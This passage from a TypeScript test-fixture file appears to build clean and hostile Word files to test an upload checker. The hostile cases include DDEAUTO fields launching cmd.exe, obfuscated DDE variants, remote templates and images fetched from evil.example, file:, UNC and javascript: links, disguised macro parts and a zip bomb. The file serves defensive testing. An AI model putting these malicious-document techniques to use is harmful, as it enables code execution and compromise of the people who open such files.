import { deflateRawSync } from 'node:zlib';
import { MB, noise } from './pdf';
import type { Bad, Good } from './pdf-cases';
import { HEAD, MAIN, NS, SICK_LINES, TEXT, body, code, field, line, mark, out, p, rel, rels, root, simple, t, typeOf, word, zip, type Part, type Word } from './word';

/** NH-463: the Word files of AC-3 and AC-5, by the rules of the spec's section 5. `want` is the code, or the codes, the spec allows; left out: any refusal. */
const R = 'http://schemas.openxmlformats.org/officeDocument/2006/relationships';
const MS = 'http://schemas.microsoft.com/office';
export const FIELDS = 'PAGE NUMPAGES SECTION SECTIONPAGES PAGEREF REF NOTEREF STYLEREF SEQ TOC TC XE INDEX HYPERLINK DATE TIME CREATEDATE SAVEDATE PRINTDATE AUTHOR TITLE SUBJECT FILENAME DOCPROPERTY SYMBOL LISTNUM FORMTEXT FORMCHECKBOX FORMDROPDOWN CITATION BIBLIOGRAPHY'.split(' ');
const blip = (attrs: string) => p(`<w:r><w:drawing><wp:inline><a:graphic><a:graphicData uri="x"><pic:pic><pic:blipFill><a:blip ${attrs}/></pic:blipFill></pic:pic></a:graphicData></a:graphic></wp:inline></w:drawing></w:r>`);
const shape = (inner: string, attrs = '') => p(`<w:r><w:pict><v:shape ${attrs}>${inner}</v:shape></w:pict></w:r>`);
const goto = (inner: string, attrs: string) => p(`<w:hyperlink ${attrs}>${inner}</w:hyperlink>`);
const part = (name: string, kind: string, inner: string): Part & { type: string } => ({ name, body: root(kind, inner), type: typeOf(kind === 'hdr' ? 'header' : kind === 'ftr' ? 'footer' : kind) });

// ================================================================================================ AC-3

const RICH: Word = {
  more: [
    // A contents list whose lines each hold a page number field, inside the list's own field.
    p(`${mark('begin')}${code(' TOC \\o &quot;1-3&quot; \\h \\z \\u ')}${mark('separate')}`), goto(t('Before you call') + field(' PAGEREF _Toc1 \\h ', '2'), 'w:anchor="_Toc1"'), p(mark('end')),
    line('Salt &amp; flour &#8211; ask Th&#xE9;r&#232;se &lt;today&gt;'), p(`${t('Sp')}${t('lit wor')}${t('ds')}<w:r><w:tab/></w:r>${t('after a tab')}`),
    p(`${t('Kept')}<w:del w:id="1" w:author="a"><w:r><w:delText>removedword</w:delText></w:r></w:del><w:ins w:id="2" w:author="a">${t(' addedword')}</w:ins>`),
    p(`<w:commentRangeStart w:id="0"/>${t('A line with a comment')}<w:commentRangeEnd w:id="0"/><w:r><w:commentReference w:id="0"/></w:r>`),
    p(`${t('A line with notes')}<w:r><w:footnoteReference w:id="1"/></w:r><w:r><w:endnoteReference w:id="1"/></w:r>`),
    goto(t('our site'), 'r:id="rId20"'), goto(t('write to us'), 'r:id="rId21"'), p(field([' HYPER', 'LINK &quot;https://marigold.example/a&quot; \\l &quot;part&quot; \\o &quot;Our site&quot; \\t &quot;_blank&quot; '], 'the site')), p(field(' HYPERLINK \\l &quot;_Toc1&quot; ')),
    ...FIELDS.filter((f) => f !== 'HYPERLINK').map((f) => p(field(` ${f} `))), p(simple(' page \\* MERGEFORMAT ')), p(field(' Date \\@ &quot;d MMMM yyyy&quot; ')), p(`${mark('begin')}${code(' FORMTEXT ')}${mark('end')}`),
    blip('r:embed="rId3"'), p('<w:r><w:drawing><wp:inline><wp:docPr id="1" name="a"><a:hlinkClick r:id="rId20"/><a:hlinkHover r:id="rId20"/></wp:docPr></wp:inline></w:drawing></w:r>'), shape('<v:imagedata r:id="rId3" o:title="a"/>', 'href="https://marigold.example/"'),
    '<!-- a comment in the code, with <w:altChunk/> and DDEAUTO in it -->', p(field(' PA<!-- a > b -->GE ')), line('A comment in the mid<!-- not this -->dle of a word.'), line('The words DDEAUTO, INCLUDETEXT and /Launch are only words here.'),
  ].join(''),
  links: [out('rId20', 'https://marigold.example/leave'), out('rId21', 'mailto:hr@marigold.example'), out('rId22', 'tel:+27000000000'), out('rId23', 'http://marigold.example/'), rel('rId24', 'footnotes', 'footnotes.xml'), rel('rId25', 'endnotes', 'endnotes.xml'), rel('rId26', 'comments', 'comments.xml'), rel('rId27', 'header', 'header1.xml'), rel('rId28', 'printerSettings', 'printerSettings/printerSettings1.bin'), rel('rId29', 'image', 'media/drawing.svg'), rel('rId30', 'theme', 'theme/theme1.xml')],
  parts: [
    part('word/footnotes.xml', 'footnotes', `<w:footnote w:id="1">${line('This is the footnoteword.')}</w:footnote>`), part('word/endnotes.xml', 'endnotes', `<w:endnote w:id="1">${line('This is the endnoteword.')}</w:endnote>`),
    part('word/comments.xml', 'comments', `<w:comment w:id="0" w:author="a">${line('This is the commentword.')}</w:comment>`), part('word/header1.xml', 'hdr', p(field(' PAGE ', '1'))),
    { name: 'word/printerSettings/printerSettings1.bin', body: noise(300, 8), type: 'application/vnd.openxmlformats-officedocument.wordprocessingml.printerSettings' }, { name: 'word/fonts/font1.odttf', body: noise(300, 9), type: 'application/vnd.openxmlformats-officedocument.obfuscatedFont' },
    { name: 'word/media/drawing.svg', body: '<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink"><defs><path id="a" d="M0 0"/></defs><use xlink:href="#a"/><image href="data:image/png;base64,AAAA"/></svg>', type: 'image/svg+xml' },
    { name: 'word/media/photo.JPG', body: noise(300, 10) }, { name: 'word/theme/theme1.xml', body: `${HEAD}<a:theme xmlns:a="x" name="a"/>`, type: 'application/vnd.openxmlformats-officedocument.theme+xml' },
    { name: 'customXml/item1.xml', body: '<b:Sources xmlns:b="x" SelectedStyle="\\APA.XSL"/>' }, { name: 'customXml/_rels/item1.xml.rels', body: rels(rel('rId1', 'customXmlProps', 'itemProps1.xml')) }, { name: 'customXml/itemProps1.xml', body: '<?xml version="1.0" encoding="utf-8" standalone="no"?><ds:datastoreItem xmlns:ds="x"/>', type: 'application/vnd.openxmlformats-officedocument.customXmlProperties+xml' },
    { name: 'docProps/core.xml', body: `${HEAD}<c:coreProperties xmlns:c="x"/>`, type: 'application/vnd.openxmlformats-package.core-properties+xml' },
  ],
  defaults: [['jpg', 'image/jpeg']],
};
const IN = ['Before you call', 'Salt & flour – ask Thérèse <today>', 'Split words', 'after a tab', 'Kept addedword', 'A line with a comment', 'our site', 'A comment in the middle of a word.', 'The words DDEAUTO, INCLUDETEXT and /Launch', 'footnoteword', 'endnoteword'];
export const GOOD_WORD: Good[] = [
  { name: 'a plain one', bytes: () => word(), words: SICK_LINES },
  { name: 'with a contents list, notes, comments, deleted text, links, pictures, every allowed field and code comments', bytes: () => word(RICH), words: [...SICK_LINES, ...IN], none: ['commentword', 'removedword'] },
  { name: 'the same, with a mark for UTF-8 at the start of a part', bytes: () => word({ ...RICH, swap: { 'word/document.xml': Buffer.concat([Buffer.from([0xef, 0xbb, 0xbf]), Buffer.from(body(TEXT + RICH.more!), 'utf8')]) } }), words: [...SICK_LINES, ...IN], none: ['commentword', 'removedword'] },
  { name: 'sizes written after the data', bytes: () => word({ how: Object.fromEntries(['[Content_Types].xml', '_rels/.rels', 'word/document.xml', 'word/styles.xml'].map((n) => [n, { after: true }])) }), words: SICK_LINES },
  { name: 'parts that are not squeezed', bytes: () => word({ how: { 'word/document.xml': { method: 0 }, '_rels/.rels': { method: 0 } } }), words: SICK_LINES },
  { name: 'a main part with another name', bytes: () => word({ mainName: 'word/document2.xml' }), words: SICK_LINES },
  { name: 'a main part in another folder, named from the top, beside a clean word/document.xml', bytes: () => word({ mainName: 'other/real.xml', main: body(line('These are the words Word shows to a reader.')), swap: { '_rels/.rels': rels(rel('rId1', 'officeDocument', '/other/real.xml')) }, parts: [{ name: 'word/document.xml', body: body(line('These decoywords are never shown to anyone.')), type: MAIN }] }), words: ['These are the words Word shows'], none: ['decoywords'] },
  { name: 'notes in parts with other names', bytes: () => word({ links: [rel('rId24', 'footnotes', 'notes/feet.xml')], parts: [part('word/notes/feet.xml', 'footnotes', `<w:footnote w:id="1">${line('This is the footnoteword.')}</w:footnote>`)] }), words: [...SICK_LINES, 'footnoteword'] },
  { name: '1,990 parts', bytes: () => word({ parts: many(1_980, 60) }), words: SICK_LINES },
];
function many(n: number, bytes: number): Part[] { return Array.from({ length: n }, (_x, i) => ({ name: `customXml/part${i}.xml`, body: `<a>${'b'.repeat(bytes)}</a>` })); }

// ================================================================================================ AC-5

const w = (name: string, o: Word | (() => Buffer), want?: Bad['want']): Bad => ({ name, bytes: typeof o === 'function' ? o : () => word(o), want });
const OLD = Buffer.concat([Buffer.from('d0cf11e0a1b11ae1', 'hex'), Buffer.alloc(504), Buffer.from('EncryptedPackage', 'utf16le'), Buffer.alloc(2000)]);
const pdfHeadOnly = Buffer.concat([Buffer.from('PK', 'latin1'), noise(500, 6)]);
export const RULE1: Bad[] = [w('a Word file locked with a password (an old Office wrapper)', () => OLD, 'PASSWORD'), w('PK and nothing of a zip after it', () => pdfHeadOnly, 'NOT_PDF_OR_WORD')];

const DOC = 'word/document.xml'; const STYLES = 'word/styles.xml';
const locked = Buffer.concat([Buffer.from([0x01, 0x99, 7, 0, 2, 0, 0x41, 0x45, 3, 8, 0])]);
/** A complete file whose directory does not reach back over the first file: two endings, two directories. */
const twoDirectories = () => { const first = word({ main: body(line('The words of the first directory in this file.')) }); return word({ zip: { before: first } }); };
export const RULE2: Bad[] = [
  w('two parts with one name', { parts: [{ name: DOC, body: body(line('Another text.')), type: MAIN }] }, 'BROKEN'),
  w('two parts with one name in another case', { parts: [{ name: 'Word/STYLES.xml', body: root('styles', '') }] }, 'BROKEN'),
  w('a name with ..', { parts: [{ name: 'word/../../a.xml', body: '<a/>' }] }, 'BROKEN'),
  w('a name with \\', { parts: [{ name: 'word\\a.xml', body: '<a/>' }] }, 'BROKEN'),
  w('a name with a / in front', { parts: [{ name: '/word/a.xml', body: '<a/>' }] }, 'BROKEN'),
  w('a locked part', { how: { [STYLES]: { flags: 1 } } }, 'BROKEN'),
  w('a part locked the newer way', { how: { [STYLES]: { flags: 1, method: 99, extra: locked } } }, 'BROKEN'),
  w('a Zip64 ending', { zip: { zip64: true } }, 'BROKEN'), w('a Zip64 ending beside an ordinary one', { zip: { zip64: 'beside' } }, 'BROKEN'),
  w('a part squeezed another way (bzip2)', { how: { [STYLES]: { method: 12, stored: noise(200, 2) } } }, 'BROKEN'),
  w('a part whose own header has another name', { how: { [STYLES]: { own: { name: 'word/stylez.xml' } } } }, 'BROKEN'),
  w('a part whose own header has the name in another case', { how: { [STYLES]: { own: { name: 'word/Styles.xml' } } } }, 'BROKEN'),
  w('a part whose own header has another method', { how: { [STYLES]: { own: { method: 0 } } } }, 'BROKEN'),
  w('a part whose own header has another size', { how: { [STYLES]: { own: { size: 40 } } } }, 'BROKEN'),
  w('a part whose own header has another squeezed size', { how: { [STYLES]: { own: { packed: 40 } } } }, 'BROKEN'),
  w('a part that unpacks to more than its stated size', { how: { [DOC]: { size: 900 } } }, 'BROKEN'),
  w('a part that unpacks to less than its stated size', { how: { [DOC]: { size: 90_000 } } }, 'BROKEN'),
  w('a part that will not unpack', { how: { [DOC]: { stored: noise(700, 12) } } }, 'BROKEN'),
  w('a part cut off in the middle', { how: { [DOC]: { stored: deflateRawSync(Buffer.from(body(TEXT))).subarray(0, 200) } } }, 'BROKEN'),
  w('70 MB in 70 parts', () => word({ parts: many(70, MB) }), 'BROKEN'),
  w('70 MB in one picture', () => word({ parts: [{ name: 'word/media/big.png', body: Buffer.alloc(70 * MB) }] }), 'BROKEN'),
  w('a zip bomb: 400 MB behind a stated 1 MB', () => word({ parts: [{ name: 'word/media/big.png', body: Buffer.alloc(400 * MB), size: MB }] }), 'BROKEN'),
  w('2,100 parts', () => word({ parts: many(2_100, 5) }), 'BROKEN'),
  w('bytes after the ending', { zip: { tail: Buffer.from('more') } }, 'BROKEN'),
  w('cut off before the ending', () => { const b = word(); return b.subarray(0, b.length - 30); }, 'BROKEN'),
  w('two whole files one after the other, two directories', twoDirectories, 'BROKEN'),
];

const any = 'application/octet-stream';
const file = (name: string, type: string = any): Word => ({ parts: [{ name, body: noise(200, 13), type }] });
export const RULE3: Bad[] = [
  ...['word/embeddings/sheet1.xlsx', 'word/embeddings/oleObject1.bin', 'word/data1.bin', 'word/activeX/activeX1.bin', 'word/tools.exe', 'word/afchunk.docx', 'word/afchunk.html', 'word/afchunk.rtf', 'word/afchunk.mht', 'word/noending', 'word/drawing1.vml', 'word/media/clip.mp4', 'customXml/item1.dat', 'word/script.js', 'printerSettings/printerSettings1.bin', 'word/media/image1.png.lnk', 'word/xml', 'word/fonts/a.otf']
    .map((n) => w(`a part named ${n}`, file(n), 'RISKY')),
  ...['printerSettings/printerSettings1.bin', 'word/other/printerSettings1.bin', 'customXml/printerSettings/a.bin'].map((n) => w(`printer settings at ${n}`, file(n, typeOf('printerSettings').replace('+xml', '')), 'RISKY')),
  ...[['word/afchunk.xhtml', 'application/xhtml+xml'], ['word/a.htm', 'application/xml'], ['word/noending', 'application/xml'], ['word/media/a.svgz', 'image/svg+xml'], ['word/a.xml.html', 'application/xml']].map(([n, y]) => w(`a part named ${n} that says it is ${y}`, { parts: [{ name: n!, body: '<a/>', type: y }] }, 'RISKY')),
  w('a macro part under its own name', file('word/vbaProject.bin'), 'RISKY'),
];
export const RULE4: Bad[] = [
  w('an XML part with no type', { parts: [{ name: 'word/more.xml', body: '<a/>', type: null }] }, 'RISKY'),
  w('a picture with no type', { parts: [{ name: 'word/media/a.gif', body: noise(50) }] }, 'RISKY'),
  w('a header under a picture\'s name', { links: [rel('rId40', 'header', 'media/h.png')], parts: [{ ...part('word/media/h.png', 'hdr', p(field(' DDEAUTO c:\\\\x '))) }] }, 'RISKY'),
  w('a picture\'s name with a font\'s type', file('word/media/a.png', 'application/x-font-ttf'), 'RISKY'),
  w('an XML part with a picture\'s type', { parts: [{ name: 'word/more.xml', body: '<a/>', type: 'image/png' }] }, 'RISKY'),
  w('an XML part with a type that is not XML', { parts: [{ name: 'word/more.xml', body: '<a/>', type: 'application/octet-stream' }] }, 'RISKY'),
  w('an SVG with an XML type', { parts: [{ name: 'word/media/a.svg', body: '<svg/>', type: 'application/xml' }] }, 'RISKY'),
  w('a font with an XML type', file('word/fonts/font1.odttf', 'application/xml'), 'RISKY'),
  w('printer settings with another type', file('word/printerSettings/printerSettings1.bin'), 'RISKY'),
  w('macros under the name of a theme', { parts: [{ name: 'word/theme/theme9.xml', body: '<a/>', type: `${MS.replace('http://schemas.microsoft.com/office', 'application/vnd.ms-office')}.vbaProject` }] }, 'RISKY'),
  w('macros under the name of a picture', file('word/media/a.png', 'application/vnd.ms-office.vbaProject'), 'RISKY'),
  w('a main part that says it may hold macros', { swap: { '[Content_Types].xml': `${HEAD}<Types xmlns="x"><Default Extension="rels" ContentType="application/xml"/><Default Extension="xml" ContentType="application/xml"/><Default Extension="png" ContentType="image/png"/><Override PartName="/word/document.xml" ContentType="application/vnd.ms-word.document.macroEnabled.main+xml"/></Types>` } }, ['RISKY', 'BROKEN']),
  ...['application/vnd.ms-word.document.macroEnabled.main+xml', 'application/vnd.ms-office.vbaProjectSignature+xml', 'application/vnd.ms-office.activeX+xml', 'application/vnd.openxmlformats-officedocument.oleObject+xml', 'application/vnd.ms-office.webextension+xml', 'application/vnd.ms-office.webextensiontaskpanes+xml']
    .map((y) => w(`an XML part of type ${y}`, { parts: [{ name: 'word/more.xml', body: '<a/>', type: y }] }, 'RISKY')),
];
const top = (...l: string[]): Word => ({ swap: { '_rels/.rels': rels(...l) } });
export const RULE5: Bad[] = [
  w('no main link', top(rel('rId1', 'extended-properties', 'word/settings.xml')), 'BROKEN'),
  w('no link file at the top', { swap: { '_rels/.rels': null } }, 'BROKEN'),
  w('no list of types', { swap: { '[Content_Types].xml': null } }, ['BROKEN', 'RISKY']),
  w('two main links to one part', top(rel('rId1', 'officeDocument', DOC), rel('rId2', 'officeDocument', DOC)), 'BROKEN'),
  w('two main links, the second written the strict way', { ...top(rel('rId1', 'officeDocument', DOC), rel('rId2', 'http://purl.oclc.org/ooxml/officeDocument/relationships/officeDocument', 'word/b.xml')), parts: [{ name: 'word/b.xml', body: body(TEXT), type: MAIN }] }, 'BROKEN'),
  w('two main links, the second in another case', { ...top(rel('rId1', 'officeDocument', DOC), rel('rId2', 'OfficeDocument', 'word/b.xml')), parts: [{ name: 'word/b.xml', body: body(TEXT), type: MAIN }] }, 'BROKEN'),
  w('a main link to a part that is not there', top(rel('rId1', 'officeDocument', 'word/missing.xml')), 'BROKEN'),
  w('a main link to a part that is not a document', top(rel('rId1', 'officeDocument', STYLES)), 'BROKEN'),
];

const pi = (at: string): Word => ({ more: at });
const inPart = (text: string): Word => ({ parts: [{ name: 'customXml/item9.xml', body: text }] });
const utf16 = (s: string) => Buffer.concat([Buffer.from([0xff, 0xfe]), Buffer.from(s, 'utf16le')]);
export const RULE6: Bad[] = [
  w('<!DOCTYPE in the document', { main: body(TEXT).replace('\r\n', '\r\n<!DOCTYPE a>') }, 'RISKY'),
  w('<!DOCTYPE with an <!ENTITY in another part', inPart('<!DOCTYPE a [<!ENTITY b "c">]><a>x</a>'), 'RISKY'),
  w('<![CDATA[ in the document', pi(line('<![CDATA[x]]>')), 'RISKY'),
  w('<![CDATA[ in a field code', pi(p(field('<![CDATA[DDE]]>AUTO c:\\\\x'))), 'RISKY'),
  w('<![CDATA[ in a picture (SVG)', { parts: [{ name: 'word/media/a.svg', body: '<svg><style><![CDATA[a]]></style></svg>', type: 'image/svg+xml' }] }, 'RISKY'),
  w('<![CDATA[ in a link file', { links: ['<![CDATA[x]]>'] }, 'RISKY'),
  w('a <?…?> in a field code', pi(p(field('DDE<?x?>AUTO c:\\\\x'))), 'RISKY'),
  w('a <?…?> before the first element', { main: body(TEXT).replace('\r\n', '\r\n<?mso-application progid="Word.Document"?>') }, 'RISKY'),
  w('a style sheet named in a <?…?> in another part', inPart('<?xml-stylesheet href="https://evil.example/a.xsl"?><a/>'), 'RISKY'),
  w('a second <?xml in the middle', inPart('<a><?xml version="1.0"?></a>'), ['RISKY', 'BROKEN']),
  w('a part in UTF-16', { parts: [{ name: 'customXml/item9.xml', body: utf16('<?xml version="1.0" encoding="UTF-16"?><a/>') }] }),
  w('a document in UTF-16 holding DDEAUTO', { main: utf16(body(TEXT + p(field(' DDEAUTO c:\\\\x '))).replace('UTF-8', 'UTF-16')) }),
  w('a part that says it is in another alphabet', inPart('<?xml version="1.0" encoding="ISO-8859-1"?><a/>')),
  w('a part that says it is in UTF-7, in single quotes', inPart("<?xml version='1.0' encoding = 'utf-7'?><a>+ADw-b+AD4-</a>")),
  w('bytes that are not UTF-8', { parts: [{ name: 'customXml/item9.xml', body: Buffer.from('<a>\xe9\xff</a>', 'latin1') }] }),
  w('an element that is never closed', { main: body(TEXT).replace('</w:body>', '') }, 'BROKEN'),
  w('a document whose last element is never closed', { main: body(TEXT).replace('</w:document>', '') }, 'BROKEN'), w('a part that stops halfway', inPart('<a><b>c</b>'), 'BROKEN'), w('a part with nothing in it', inPart(HEAD), 'BROKEN'),
  w('elements closed in the wrong order', inPart('<a><b></a></b>'), 'BROKEN'),
  w('two first elements', inPart('<a/><b/>'), 'BROKEN'),
  w('a loose & in a value', inPart('<a b="c & d"/>'), 'BROKEN'),
  w('a comment with no end', inPart('<a><!-- b </a>'), 'BROKEN'),
];

const ext = (type: string, target: string, mode = 'External'): Word => ({ links: [rel('rId40', type, target, mode)] });
const here = (type: string): Word => ({ links: [rel('rId40', type, 'theme/theme9.xml')], parts: [{ name: 'word/theme/theme9.xml', body: '<a/>' }] });
export const RULE7: Bad[] = [
  ...['image', 'attachedTemplate', 'header', 'video', 'audio', 'styles', 'customXml', 'http://schemas.microsoft.com/office/2007/relationships/media'].map((y) => w(`a link of type ${y} to the web`, ext(y, 'https://evil.example/a'), 'RISKY')),
  ...['file:///c:/a.exe', '\\\\evil.example\\a', '//evil.example/a', 'javascript:alert(1)', 'ftp://evil.example/a', 'smb://evil.example/a', 'www.marigold.example', 'marigold.example', 'data:text/html,a', 'ms-word:ofe|u|https://evil.example/a', ''].map((a) => w(`a hyperlink to "${a}"`, ext('hyperlink', a), 'RISKY')),
  w('a picture from the web, "external" with a space and in small letters', ext('image', 'https://evil.example/a', ' external '), 'RISKY'),
  w('a picture from the web, "External" with a coded letter', ext('image', 'https://evil.example/a', '&#69;xternal'), 'RISKY'),
  w('a hyperlink to file: with a coded letter', ext('hyperlink', '&#x66;ile:///c:/a.exe'), 'RISKY'),
  w('a picture from the web in the links of a header', { links: [rel('rId27', 'header', 'header1.xml')], parts: [part('word/header1.xml', 'hdr', line('a')), { name: 'word/_rels/header1.xml.rels', body: rels(out('rId1', 'https://evil.example/a', 'image')) }] }, 'RISKY'),
  w('a template from the web in the links of the settings', { parts: [{ name: 'word/_rels/settings.xml.rels', body: rels(out('rId1', 'https://evil.example/a.dotm', 'attachedTemplate')) }] }, 'RISKY'),
  w('a link to the web at the top of the file', top(rel('rId1', 'officeDocument', DOC), out('rId2', 'https://evil.example/a', 'metadata/thumbnail')), 'RISKY'),
  w('a picture from the web in the links of a part in another folder', { parts: [{ name: 'customXml/item9.xml', body: '<a/>' }, { name: 'customXml/_rels/item9.xml.rels', body: rels(out('rId1', 'https://evil.example/a', 'image')) }] }, 'RISKY'),
  w('a link id used twice', { links: [out('rId40', 'https://marigold.example'), rel('rId40', 'image', 'media/image1.png')] }, 'RISKY'),
  w('a link id used twice, in another case and with a space', { links: [out(' RID3 ', 'https://marigold.example')] }, 'RISKY'),
  ...[`${MS}/2006/relationships/vbaProject`, 'oleObject', 'package', 'control', `${MS}/2006/relationships/activeXControlBinary`, 'aFChunk', `${MS}/2011/relationships/webextension`, `${MS}/2011/relationships/webextensiontaskpanes`, 'attachedTemplate', 'subDocument', 'frame', 'mailMergeSource', 'OLEOBJECT'].map((y) => w(`a link inside the file of type ${y.split('/').at(-1)}`, here(y), 'RISKY')),
];

const WEB = out('rId40', 'https://marigold.example/a.png');
const uses = (more: string): Word => ({ more, links: [WEB] });
export const RULE8: Bad[] = [
  w('a picture (r:embed)', uses(blip('r:embed="rId40"')), 'RISKY'), w('a picture (r:link)', uses(blip('r:link="rId40"')), 'RISKY'),
  w('a picture in a shape (v:imagedata)', uses(shape('<v:imagedata r:id="rId40"/>')), 'RISKY'),
  w('a shape\'s fill', uses(shape('<v:fill r:id="rId40" type="frame"/>')), 'RISKY'), w('a shape\'s fill, by o:relid', uses(shape('<v:fill o:relid="rId40"/>')), 'RISKY'), w('a shape\'s line', uses(shape('<v:stroke o:relid="rId40"/>')), 'RISKY'),
  w('the page background', { main: root('document', `<w:background w:color="FFFFFF"><v:background><v:fill r:id="rId40"/></v:background></w:background><w:body>${TEXT}</w:body>`), links: [WEB] }, 'RISKY'),
  w('a movie', uses(p('<w:r><w:movie r:id="rId40"/></w:r>')), 'RISKY'), w('a frame', uses(p('<w:r><w:frame><w:sourceFileName r:id="rId40"/></w:frame></w:r>')), 'RISKY'),
  w('a font', { links: [rel('rId41', 'fontTable', 'fontTable.xml')], parts: [part('word/fontTable.xml', 'fonts', '<w:font w:name="a"><w:embedRegular r:id="rId1"/></w:font>'), { name: 'word/_rels/fontTable.xml.rels', body: rels(out('rId1', 'https://evil.example/a')) }] }, 'RISKY'),
  w('a style sheet for saving', { swap: { 'word/settings.xml': root('settings', '<w:saveThroughXslt r:id="rId1"/>') }, parts: [{ name: 'word/_rels/settings.xml.rels', body: rels(out('rId1', 'https://evil.example/a.xsl')) }] }, 'RISKY'),
  w('a picture in a header', { links: [rel('rId27', 'header', 'header1.xml')], parts: [part('word/header1.xml', 'hdr', blip('r:embed="rId1"')), { name: 'word/_rels/header1.xml.rels', body: rels(out('rId1', 'https://evil.example/a')) }] }, 'RISKY'),
  w('a picture, the id in another case', uses(blip('r:embed="RID40"')), 'RISKY'), w('a picture, the id with a space', uses(blip('r:embed=" rId40"')), 'RISKY'), w('a picture, the id with a coded line break', uses(blip('r:embed="rId40&#10;"')), 'RISKY'), w('a picture, the id with a tab in the links', { more: blip('r:embed="rId40"'), links: [out('rId40&#9;', 'https://marigold.example')] }, 'RISKY'),
  w('a picture, the id with a coded letter, under another prefix', uses(blip('xmlns:z="' + R + '" z:embed="&#114;Id40"')), 'RISKY'),
  ...['src', 'althref', 'o:althref', 'href', 'o:href'].map((a) => w(`an address straight on a picture (${a})`, { more: shape(`<v:imagedata ${a}="https://evil.example/a.png"/>`) }, 'RISKY')),
  w('an address straight on a shape\'s fill (src)', { more: shape('<v:fill src="https://evil.example/a.png"/>') }, 'RISKY'),
  w('an address straight on a shape (href to file:)', { more: shape('', 'href="file://evil.example/a"') }, 'RISKY'), w('an address straight on a shape (href to \\\\)', { more: shape('', 'href="\\\\evil.example\\a"') }, 'RISKY'),
  ...['<image href="https://evil.example/a.png"/>', '<image xlink:href="https://evil.example/a.png"/>', '<use xlink:href="https://evil.example/a.svg#b"/>', '<image href="data:text/html,a"/>', '<image href="&#104;ttps://evil.example/a"/>'].map((x) => w(`in an SVG: ${x}`, { parts: [{ name: 'word/media/a.svg', body: `<svg xmlns:xlink="x">${x}</svg>`, type: 'image/svg+xml' }] }, 'RISKY')),
];

const ELEMENTS = ['w:altChunk r:id="rId3"', 'w:subDoc r:id="rId3"', 'w:object', 'w:control', 'w:attachedTemplate', 'w:mailMerge', 'w15:webVideoPr embeddedHtml="a"'];
const el = (x: string) => `<${x}/>`;
export const RULE9: Bad[] = [
  ...ELEMENTS.map((x) => w(`the element ${x.split(' ')[0]}`, { more: el(x) }, 'RISKY')),
  ...ELEMENTS.map((x) => { const n = x.split(' ')[0]!.split(':')[1]!; return w(`the element ${n.toUpperCase()} under another prefix`, { more: `<z:${n.toUpperCase()} xmlns:z="x"/>` }, 'RISKY'); }),
  w('altChunk with no prefix', { more: '<altChunk xmlns="x"/>' }, 'RISKY'),
  w('an object in a footnote', { links: [rel('rId24', 'footnotes', 'footnotes.xml')], parts: [part('word/footnotes.xml', 'footnotes', `<w:footnote w:id="1">${p('<w:r><w:object/></w:r>')}</w:footnote>`)] }, 'RISKY'),
  w('a mail merge in the settings', { swap: { 'word/settings.xml': root('settings', '<w:mailMerge><w:query w:val="SELECT"/></w:mailMerge>') } }, 'RISKY'),
  w('an altChunk in a part nothing points to', { parts: [{ name: 'other/loose.xml', body: root('hdr', '<w:altChunk/>') }] }, 'RISKY'),
];

const DDE = ' DDEAUTO c:\\\\windows\\\\system32\\\\cmd.exe &quot;/k calc&quot; ';
const loose = (name: string, inner: string): Word => ({ parts: [{ name, body: root('hdr', p(inner)) }] });
export const RULE10: Bad[] = [
  ...['DDE', 'DDEAUTO', 'INCLUDETEXT', 'INCLUDEPICTURE', 'INCLUDE', 'IMPORT', 'LINK', 'EMBED', 'DATABASE', 'MACROBUTTON', 'GOTOBUTTON', 'IF', 'QUOTE', 'SET', 'ASK', 'FILLIN', 'AUTOTEXT', 'PRINT', 'RD', 'MERGEFIELD', 'EQ', 'PAGEX', 'ddeauto'].map((f) => w(`the field ${f}`, { more: p(field(` ${f} &quot;https://evil.example/a&quot; `)) }, 'RISKY')),
  w('DDEAUTO split in pieces', { more: p(field([' DD', 'EAU', 'TO c:\\\\x '])) }, 'RISKY'),
  w('DDE split over two paragraphs', { more: p(mark('begin') + code(' D')) + p(code('DE a b ') + mark('separate') + t('x') + mark('end')) }, 'RISKY'),
  w('DDEAUTO after a harmless looking first piece', { more: p(field(['   ', '\t', 'DDEAUTO c:\\\\x '])) }, 'RISKY'),
  w('DDEAUTO with a letter as an & code', { more: p(field(' &#68;DEAUTO c:\\\\x ')) }, 'RISKY'),
  w('DDEAUTO with a comment in it', { more: p(field(' DDE<!-- a > b -->AUTO c:\\\\x ')) }, 'RISKY'),
  w('DDEAUTO in w:fldSimple', { more: p(simple(DDE)) }, 'RISKY'), w('DDE in w:fldSimple by & code', { more: p(simple('&#x44;DE a b')) }, 'RISKY'),
  w('DDEAUTO with no shown result', { more: p(mark('begin') + code(DDE) + mark('end')) }, 'RISKY'),
  w('DDEAUTO in w:delInstrText', { more: p(mark('begin') + code(DDE, 'delInstrText') + mark('separate') + mark('end')) }, 'RISKY'),
  w('DDEAUTO under another prefix', { more: `<z:p xmlns:z="http://schemas.openxmlformats.org/wordprocessingml/2006/main"><z:r><z:fldChar z:fldCharType="begin"/></z:r><z:r><z:instrText>${DDE}</z:instrText></z:r><z:r><z:fldChar z:fldCharType="end"/></z:r></z:p>` }, 'RISKY'),
  w('DDEAUTO inside an allowed field', { more: p(mark('begin') + code(' REF a ') + field(DDE) + mark('separate') + mark('end')) }, 'RISKY'),
  w('DDEAUTO in the shown part of an allowed field', { more: p(mark('begin') + code(' TOC ') + mark('separate') + field(DDE) + mark('end')) }, 'RISKY'),
  w('a field that starts with another field', { more: p(mark('begin') + field(' PAGE ', 'DDEAUTO') + code(' c:\\\\x ') + mark('separate') + mark('end')) }, 'RISKY'),
  w('a field that starts with another field, an allowed code after it', { more: p(mark('begin') + field(' PAGE ', 'DDEAUTO c:\\x') + code(' PAGE ') + mark('separate') + mark('end')) }, 'RISKY'),
  w('code outside a field', { more: p(code(' PAGE ')) }, 'RISKY'), w('deleted code outside a field', { more: p(code(DDE, 'delInstrText')) }, 'RISKY'), w('a field left open', { more: p(mark('begin') + code(' PAGE ') + mark('separate') + t('x')) }, 'RISKY'),
  w('an end with no field', { more: p(mark('end')) }, 'RISKY'),
  w('DDEAUTO in a header', { links: [rel('rId27', 'header', 'header1.xml')], parts: [part('word/header1.xml', 'hdr', p(field(DDE)))] }, 'RISKY'),
  w('DDEAUTO in a comment', { links: [rel('rId26', 'comments', 'comments.xml')], parts: [part('word/comments.xml', 'comments', `<w:comment w:id="0">${p(field(DDE))}</w:comment>`)] }, 'RISKY'),
